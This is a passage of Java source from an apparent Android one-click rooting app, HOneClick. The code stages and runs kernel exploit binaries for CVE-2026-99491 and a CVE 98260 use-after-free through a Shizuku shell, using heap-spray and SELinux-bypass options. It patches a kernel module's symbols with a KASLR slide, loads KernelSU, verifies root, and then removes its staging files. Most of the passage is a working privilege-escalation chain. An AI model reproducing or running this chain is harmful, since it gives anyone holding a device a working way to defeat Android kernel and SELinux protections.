        log("98260 已启动；静默等待 " + TimeUnit.MILLISECONDS.toSeconds(
                CVE_98260_QUIET_WAIT_MS) + " 秒后再验收。");
        Thread.sleep(CVE_98260_QUIET_WAIT_MS);

        long deadline = System.currentTimeMillis() + CVE_98260_ROOT_TIMEOUT_MS;
        while (System.currentTimeMillis() < deadline) {
            String snapshot = probe(
                    "echo __H1_ID__; "
                            + cve98260SuCommand("-c 'id' 2>/dev/null")
                            + "; echo __H1_LOG__; tail -n 80 " + WORK
                            + "/cve98260.log 2>/dev/null; echo __H1_PID__; "
                            + "pidof cve98260_plant 2>/dev/null");
            int idAt = snapshot.indexOf("__H1_ID__");
            int logAt = snapshot.indexOf("__H1_LOG__");
            int pidAt = snapshot.indexOf("__H1_PID__");
            String id = idAt >= 0
                    ? snapshot.substring(idAt + "__H1_ID__".length(),
                            logAt >= 0 ? logAt : snapshot.length()).trim()
                    : snapshot.trim();
            String tail = logAt >= 0
                    ? snapshot.substring(logAt + "__H1_LOG__".length(),
                            pidAt >= 0 ? pidAt : snapshot.length()).trim()
                    : "";
            String running = pidAt >= 0
                    ? snapshot.substring(pidAt + "__H1_PID__".length()).trim()
                    : "";

            if (id.contains("uid=0")) {
                log("98260 root 通道已就绪：" + id.replace("\n", " | "));
                return;
            }
            if (tail.contains("unsafe state; holding process")
                    || tail.contains("leak failed")) {
                logImportantLines(tail, "");
                throw new IllegalStateException(
                        "98260 本轮回收失败并已停放 UAF 进程；请重启设备后再试");
            }
            if (running.isEmpty() && tail.isEmpty())
                throw new IllegalStateException(
                        "98260 进程未启动且没有日志；请重启设备后重试");

            logImportantLines(tail, "");
            progress(Math.min(78, progressValue + 1));
            Thread.sleep(CVE_98260_POLL_INTERVAL_MS);
        }
        throw new IllegalStateException("98260 等待 root 超时；请重启设备后再次运行");
    }

    private void logImportantLines(String text, String prefix) {
        int shown = 0;
        for (String line : text.split("\\r?\\n")) {
            String trimmed = line.trim();
            if (trimmed.isEmpty()) continue;
            if (!prefix.isEmpty() && !trimmed.contains(prefix)) continue;
            log("  " + (trimmed.length() > 220 ? trimmed.substring(0, 220) + "…" : trimmed));
            if (++shown >= 12) return;
        }
    }

    private void finishRoot(ExploitChoice route, boolean reused) {
        markFirstRootOfBoot();
        cleanupStagingAfterSuccess();
        setKernelState("运行中", StatusTone.SUCCESS);
        stage("完成", 100);
        ui.post(() -> uiState.completeCurrentStage());
        progress(100);
        showRootReady();
        log(reused
                ? "🎉 root 已就绪；已复用当前内核中的 " + manager.getDisplayName() + "。"
                : "🎉 root 成功；利用链 " + route.getLabel()
                        + "，" + manager.getDisplayName() + " 管理器已可管理授权与模块。");
        log("已停留在 HOneClick；可在 02 打开 " + manager.getDisplayName() + " 管理器。");
    }

    private void cleanupStagingAfterSuccess() {
        String work = WORK;
        StringBuilder cmd = new StringBuilder(
                "rm -f /data/local/tmp/exp117 /data/local/tmp/exp125 /data/local/tmp/ko_patch"
                        + " /data/local/tmp/ko_syms-117.txt /data/local/tmp/ko_syms-125.txt"
                        + " /data/local/tmp/ksu-template-117.ko /data/local/tmp/ksu-template-125.ko"
                        + " /data/local/tmp/ksu-patched.ko /data/local/tmp/ksu-patched-125.ko"
                        + " /data/local/tmp/ksud /data/local/tmp/root_stage.sh");
        if (work != null && work.matches("^/data/local/tmp/honor-run-[0-9a-fA-F]+$")) {
            cmd.append(" && rm -rf '").append(work).append("'");
        }
        String rmCmd = cmd.toString();
        try {
            String out = probe("timeout 15 /system/bin/su -c \"" + rmCmd
                    + "\" 2>/dev/null || (" + rmCmd + ")").trim();
            if (!out.isEmpty()) {
                log("清理提示：" + out);
            }
            log("已清理本次临时目录与暂存文件。");
        } catch (Throwable t) {
            log("清理临时文件失败（不影响 Root）：" + t);
        }
    }

    private String initializeKernelSU() throws Exception {
            shell("cp " + WORK + "/root_stage.sh /data/local/tmp/root_stage.sh"
                    + " && chmod 755 /data/local/tmp/root_stage.sh");
            String grant = shell("cd " + WORK + " && ./ksu_grant");
            if (!grant.contains("grant_root_rc=0") || !grant.contains("ROOT_STAGE_OK"))
                throw new IllegalStateException(manager.getDisplayName() + " root fd 初始化失败");
            String rootIdentity = shell("cat " + WORK + "/root_id").trim();
            log("root identity: " + rootIdentity.replace("\n", " | "));
            if (!rootIdentity.contains("uid=0(root)") || !rootIdentity.contains("context=u:r:ksu:s0"))
                throw new IllegalStateException(manager.getDisplayName() + " root 身份验收失败");
            // Check from a fresh shell without env/timeout, which bypass
            // mksh's access() preflight and can hide broken cached credentials.
            String directSu = shell("/system/bin/su -c id").trim();
            log("direct su identity: " + directSu.replace("\n", " | "));
            if (!directSu.contains("uid=0(root)") || !directSu.contains("context=u:r:ksu:s0"))
                throw new IllegalStateException(
                        "普通 shell su 验收失败；请重启设备后重新提权，避免复用旧 " + manager.getDisplayName() + " 模块");
            return grant;
    }

    private Map<String, Long> loadSymbols(String assetName) throws Exception {
        return parseSymbolMap(readAsset(assetName));
    }

    static Map<String, Long> parseSymbolMap(byte[] data) {
        Map<String, Long> map = new HashMap<>(180000);
        for (String line : new String(data, StandardCharsets.UTF_8).split("\n")) {
            String s = line.trim();
            String[] parts = s.split("\\s+", 3);
            if (parts.length < 2) continue;
            try {
                long value = Long.parseUnsignedLong(parts[0], 16);
                String name;
                if (parts.length == 3 && parts[1].length() == 1
                        && Character.isLetter(parts[1].charAt(0))) {
                    name = parts[2];
                } else {
                    int sp = s.indexOf(' ');
                    name = s.substring(sp + 1).trim();
                }
                map.put(name, value);
            } catch (NumberFormatException ignored) {}
        }
        return map;
    }

    private static byte[] patchModule(byte[] raw, Map<String, Long> symbols, long slide) {
        ByteBuffer b = ByteBuffer.wrap(raw).order(ByteOrder.LITTLE_ENDIAN);
        long shoff = b.getLong(0x28);
        int shentsize = b.getShort(0x3a) & 0xffff;
        int shnum = b.getShort(0x3c) & 0xffff;
        int shstr = b.getShort(0x3e) & 0xffff;
        int symSec = -1, modInfoSec = -1;
        for (int i = 0; i < shnum; i++) {
            int p = (int)(shoff + (long) i * shentsize);
            int type = b.getInt(p + 4);
            if (type == 2) symSec = i;
        }
        if (symSec < 0) throw new IllegalStateException("module 无 symtab");
        int shstrHdr = (int)(shoff + (long) shstr * shentsize);
        int shstrOff = (int)b.getLong(shstrHdr + 24);
        int shstrSize = (int)b.getLong(shstrHdr + 32);
        for (int i = 0; i < shnum; i++) {
            int p = (int)(shoff + (long) i * shentsize);
            int nameOff = b.getInt(p);
            if (nameOff <= 0 || nameOff >= shstrSize) continue;
            int end = shstrOff + nameOff;
            while (end < shstrOff + shstrSize && raw[end] != 0) end++;
            String name = new String(raw, shstrOff + nameOff,
                    end - shstrOff - nameOff, StandardCharsets.UTF_8);
            if (".modinfo".equals(name)) modInfoSec = i;
        }
        int symHdr = (int)(shoff + (long) symSec * shentsize);
        int symOff = (int)b.getLong(symHdr + 24);
        int symSize = (int)b.getLong(symHdr + 32);
        int link = b.getInt(symHdr + 40);
        int strHdr = (int)(shoff + (long) link * shentsize);
        int strOff = (int)b.getLong(strHdr + 24);
        int strSize = (int)b.getLong(strHdr + 32);
        int patched = 0;
        int repaired = 0;
        int undefined = 0;
        for (int p = symOff; p + 24 <= symOff + symSize; p += 24) {
            int nameOff = b.getInt(p);
            int shndx = b.getShort(p + 6) & 0xffff;
            if (shndx == 0xffff) {
                if (modInfoSec < 0) throw new IllegalStateException(
                        "module 含损坏节索引但无 .modinfo");
                b.putShort(p + 6, (short)modInfoSec);
                repaired++;
                continue;
            }
            if (nameOff <= 0 || nameOff >= strSize) continue;
            int end = strOff + nameOff;
            while (end < strOff + strSize && raw[end] != 0) end++;
            String name = new String(raw, strOff + nameOff, end - strOff - nameOff,
                    StandardCharsets.UTF_8);
            if (shndx != 0) continue;
            undefined++;
            Long value = symbols.get(name);
            if (value == null) continue;
            b.putShort(p + 6, (short)0xfff1);
            b.putLong(p + 8, value + slide);
            patched++;
        }
        if (patched == 0) throw new IllegalStateException(
                "模块符号补丁为空（未定义=" + undefined + "，匹配=" + patched + "）");
        if (repaired > 0) {
            Log.i("HOneClick", "module repaired section indexes=" + repaired);
        }
        return raw;
    }

    private String shell(String command) throws Exception {
        Process p = shellProcess(command);
        try (OutputStream ignored = p.getOutputStream()) {
        }
        ByteArrayOutputStream stdout = new ByteArrayOutputStream();
        ByteArrayOutputStream stderr = new ByteArrayOutputStream();
        Thread[] readers = new Thread[]{
                new Thread(() -> drainProcessStream(p, false, stdout), "honor-stdout"),
                new Thread(() -> drainProcessStream(p, true, stderr), "honor-stderr")
        };
        for (Thread reader : readers) reader.start();
        boolean exited = p.waitFor(20, TimeUnit.MINUTES);
        int code = exited ? p.exitValue() : -1;
        if (!exited) p.destroy();
        for (Thread reader : readers) reader.join(10000);
        String out = new String(stdout.toByteArray(), StandardCharsets.UTF_8);
        String err = new String(stderr.toByteArray(), StandardCharsets.UTF_8);
        if (code != 0)
            logError("命令返回 " + code + (err.isBlank() ? "" : "：" + err.trim()));
        else if (!err.isBlank())
            log("stderr: " + err.trim());
        if (!exited) throw new IllegalStateException("shell 命令执行超时");
        return out + err;
    }

    private Process shellProcess(String command) throws Exception {
        IBinder binder = Shizuku.getBinder();
        if (binder == null || !binder.pingBinder())
            throw new IllegalStateException("Shizuku binder 不可用");
        IShizukuService service = IShizukuService.Stub.asInterface(
                new ShizukuBinderWrapper(binder));
        IRemoteProcess remote = service.newProcess(
                new String[]{"sh", "-c", command},
                new String[]{"PATH=/system/bin:/system/xbin:/data/adb/ksu/bin",
                        "HOME=/data/local/tmp", "TMPDIR=/data/local/tmp",
                        "HONOR_WORK=" + (WORK == null ? "/data/local/tmp/honor" : WORK)},
                "/data/local/tmp");
        if (remote == null) throw new IllegalStateException("Shizuku 拒绝启动 shell");
        return new RemoteProcess(remote);
    }

    private void stageAsset(String name, String dest, String mode) throws Exception {
        Process p = shellProcess("cat > '" + dest + "'; chmod " + mode + " '" + dest + "'");
        try (InputStream in = getAssets().open(name); OutputStream out = p.getOutputStream()) {
            byte[] buffer = new byte[65536];
            int n;
            while ((n = in.read(buffer)) > 0) {
                out.write(buffer, 0, n);
            }
            out.flush();
        }
        int code = p.waitFor();
        if (code != 0) {
            String error = readAll(p.getErrorStream());
            logError("[文件失败] " + name + " exit=" + code + "\n" + error);
            throw new IllegalStateException("stage failed: " + name);
        }
    }

    private void prepareWorkDirectory() throws Exception {
        String candidate = "/data/local/tmp/honor-run-"
                + Long.toHexString(System.nanoTime());
        shell("mkdir -m 711 '" + candidate + "'");
        String check = shell("test -d '" + candidate
                + "' && test -w '" + candidate + "' && echo WORKDIR_OK");
        if (!check.contains("WORKDIR_OK"))
            throw new IllegalStateException("无法创建可写工作目录：" + candidate);
        WORK = candidate;
        log("staging=" + WORK);
    }

    private void stageBytes(String name, byte[] data, String mode) throws Exception {
        Process p = shellProcess("cat > '" + WORK + "/" + name + "'; chmod " + mode + " '" + WORK + "/" + name + "'");
        try (OutputStream out = p.getOutputStream()) { out.write(data); out.flush(); }
        int code = p.waitFor();
        if (code != 0) {
            String error = readAll(p.getErrorStream());
            logError("[文件失败] " + name + " exit=" + code + "\n" + error);
            throw new IllegalStateException("stage bytes failed: " + name);
        }
    }

    private byte[] readAsset(String name) throws Exception {
        try (InputStream in = getAssets().open(name)) { return readAllBytes(in); }
    }

    private static byte[] readAllBytes(InputStream in) throws Exception {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        copy(in, out);
        return out.toByteArray();
    }

    private static String readAll(InputStream in) throws Exception {
        return new String(readAllBytes(in), StandardCharsets.UTF_8);
    }

    private static void copy(InputStream in, OutputStream out) throws Exception {
        byte[] b = new byte[65536]; int n;
        while ((n = in.read(b)) > 0) out.write(b, 0, n);
    }

    private static void drainProcessStream(
            Process process, boolean stderr, OutputStream out) {
        try {
            InputStream in = stderr
                    ? process.getErrorStream() : process.getInputStream();
            copy(in, out);
        } catch (Throwable ignored) {
        }
    }

    private static String hex(long v) { return "0x" + Long.toHexString(v); }
    private static String emptyAsUnknown(String s) {
        return s == null || s.isEmpty() ? "未知" : s;
    }
    private static String toHex(byte[] bytes) {
        StringBuilder out = new StringBuilder(bytes.length * 2);
        for (byte b : bytes) out.append(String.format("%02x", b & 0xff));
        return out.toString();
    }
    private static byte[] hexToBytes(String hex) {
        byte[] out = new byte[hex.length() / 2];
        for (int i = 0; i < out.length; i++)
            out[i] = (byte)Integer.parseInt(hex.substring(i * 2, i * 2 + 2), 16);
        return out;
    }

    private static final class RemoteProcess extends Process {
        private final IRemoteProcess remote;
        private OutputStream stdin;
        private InputStream stdout;
        private InputStream stderr;
        private Integer exitCode;

        RemoteProcess(IRemoteProcess remote) { this.remote = remote; }

        @Override
        public synchronized OutputStream getOutputStream() {
            if (stdin == null) {
                try {
                    stdin = new ParcelFileDescriptor.AutoCloseOutputStream(
                            remote.getOutputStream());
                } catch (Throwable t) {
                    throw new RuntimeException("打开远程 stdin 失败", t);
                }
            }
            return stdin;
        }

        @Override
        public synchronized InputStream getInputStream() {
            if (stdout == null) {
                try {
                    stdout = new ParcelFileDescriptor.AutoCloseInputStream(
                            remote.getInputStream());
                } catch (Throwable t) {
                    throw new RuntimeException("打开远程 stdout 失败", t);
                }
            }
            return stdout;
        }

        @Override
        public synchronized InputStream getErrorStream() {
            if (stderr == null) {
                try {
                    stderr = new ParcelFileDescriptor.AutoCloseInputStream(
                            remote.getErrorStream());
                } catch (Throwable t) {
                    throw new RuntimeException("打开远程 stderr 失败", t);
                }
            }
            return stderr;
        }

        @Override
        public synchronized int waitFor() throws InterruptedException {
            try {
                exitCode = remote.waitFor();
                return exitCode;
            } catch (Throwable t) {
                throw new RuntimeException("等待远程进程失败", t);
            }
        }

        @Override
        public synchronized boolean waitFor(long timeout, TimeUnit unit)
                throws InterruptedException {
            try {
                boolean exited = remote.waitForTimeout(timeout, unit.toString());
                if (exited) exitCode = remote.exitValue();
                return exited;
            } catch (Throwable t) {
                throw new RuntimeException("限时等待远程进程失败", t);
            }
        }

        @Override
        public synchronized int exitValue() {
            try {
                if (exitCode == null) exitCode = remote.exitValue();
                return exitCode;
            } catch (Throwable t) {
                throw new IllegalThreadStateException("远程进程仍在运行");
            }
        }

        @Override
        public void destroy() {
            try {
                remote.destroy();
            } catch (Throwable ignored) {}
        }

        @Override
        public boolean isAlive() {
            try {
                return remote.alive();
            } catch (Throwable ignored) {
                return false;
            }
        }
    }

    private void stage(String name) {
        stage(name, Math.min(94, progressValue + 10));
    }

    private void stage(String name, int targetProgress) {
        progress(Math.max(progressValue, Math.min(100, targetProgress)));
        ui.post(() -> uiState.startStage(name));
    }

    private void progress(int p) {
        progressValue = p;
        ui.post(() -> uiState.setProgress(p));
    }

    private void log(String s) {
        Log.i("HOneClick", s);
        ui.post(() -> uiState.appendLog(s, false));
    }

    private void logError(String s) {
        Log.e("HOneClick", s);
        ui.post(() -> uiState.appendLog(s, true));
    }

    private void setKernelState(String label, StatusTone tone) {
        ui.post(() -> uiState.updateManager(label, uiState.getManagerInstalled(), tone));
    }

    private void setSystemStatus(String title, String detail, boolean active) {
        setSystemStatus(title, detail,
                active ? StatusTone.READY : StatusTone.RUNNING, active);
    }

    private void setSystemStatus(String title, String detail, StatusTone tone, boolean active) {
        ui.post(() -> uiState.setStatus(title, detail, tone, active));
    }

    private void setSystemStatus(UiText title, UiText detail, StatusTone tone, boolean active) {
        ui.post(() -> uiState.setStatus(title, detail, tone, active));
    }

    private String legacyKey(SupportedKernelSpec spec) {
        String v = spec.getVersion();
        if (v.contains("g928d1bb4f1d7")) return "109";
        if (v.contains("ge186062ea75f")) return "115";
        return "117";
    }

    private void runCve99491Pipeline(String kernel) throws Exception {
        SupportedKernelSpec spec = SupportedKernels.find(kernel);
        if (spec == null || !spec.getRoutes().contains(ExploitChoice.CVE_99491))
            throw new IllegalStateException("当前内核不支持 CVE-2026-99491：" + kernel);
        String expAsset = spec.getExpAsset();
        String expName = spec.getExpName();
        String buildLabel = expAsset.startsWith("exp/") ? expAsset.substring(4) : "";
        String symsAsset = buildLabel.isEmpty()
                ? manager.getKoSyms117()
                : manager.getSymsDir() + "/" + buildLabel + ".txt";
        String lkmAsset = buildLabel.isEmpty()
                ? manager.getLegacyLkm().get(legacyKey(spec))
                : manager.getLkmDir() + "/" + buildLabel + ".ko";
        String devSyms = spec.getSymsName();
        String devLkm = spec.getLkmName();
        stage("准备 CVE-2026-99491 组件");
        stageAsset(expAsset, WORK + "/" + expName, "755");
        stageAsset("ko_patch", WORK + "/ko_patch", "755");
        stageAsset(symsAsset, WORK + "/" + devSyms, "644");
        stageAsset(lkmAsset, WORK + "/" + devLkm, "644");
        shell("cp " + WORK + "/ko_patch " + WORK + "/" + devSyms + " "
                + WORK + "/" + devLkm + " " + WORK + "/ksud "
                + WORK + "/root_stage.sh /data/local/tmp/"
                + " && chmod 755 /data/local/tmp/ko_patch /data/local/tmp/ksud"
                + " /data/local/tmp/root_stage.sh"
                + " && chmod 644 /data/local/tmp/" + devSyms
                + " /data/local/tmp/" + devLkm);

        stage("执行 CVE-2026-99491 SELinux 提权");
        String out = shell("cd " + WORK
                + " && ./" + expName + " --stage pwn --no-avc --spray 512");
        logImportantLines(out, "");
        if (!out.contains("LOADKSU DONE module_live=1"))
            throw new IllegalStateException("99491 permissive/模块加载失败");

        stage("初始化 " + manager.getDisplayName() + " 用户态");
        String grant = initializeKernelSU();
        log(grant.trim());
    }

    private void showRootReady() {
        ui.post(() -> {
            uiState.setRootReady(true);
            uiState.updateManager("运行中", isOfficialManagerInstalled(), StatusTone.SUCCESS);
            uiState.setStatus("Root 已就绪",
                    UiText.of("%s root fd 验收通过 · 本次启动有效",
                            manager.getDisplayName()),
                    StatusTone.SUCCESS, true);
        });
    }

    private void launchPackage(String pkg) {
        Intent i = getPackageManager().getLaunchIntentForPackage(pkg);
        if (i != null) startActivity(i);
        else Toast.makeText(this, I18n.t("未安装：") + pkg, Toast.LENGTH_LONG).show();
    }
}
